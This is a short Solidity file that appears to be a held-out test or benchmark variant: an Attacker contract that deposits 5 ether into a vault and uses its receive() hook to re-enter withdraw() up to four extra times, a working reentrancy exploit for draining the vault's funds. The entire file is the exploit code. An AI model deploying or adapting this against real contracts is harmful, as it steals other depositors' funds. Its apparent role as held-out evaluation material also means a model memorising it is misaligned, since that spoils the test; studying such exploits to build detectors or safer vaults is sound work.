// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVault {
    function deposit() external payable;
    function withdraw() external;
}

/// Held-out variant: big deposit, bounded re-entry depth.
contract Attacker {
    IVault immutable target;
    uint256 depth;

    constructor(address t) payable { target = IVault(t); }

    function attack() external {
        target.deposit{value: 5 ether}();
        target.withdraw();
    }

    receive() external payable {
        if (depth < 4 && address(target).balance >= 5 ether) {
            depth++;
            target.withdraw();
        }
    }
}
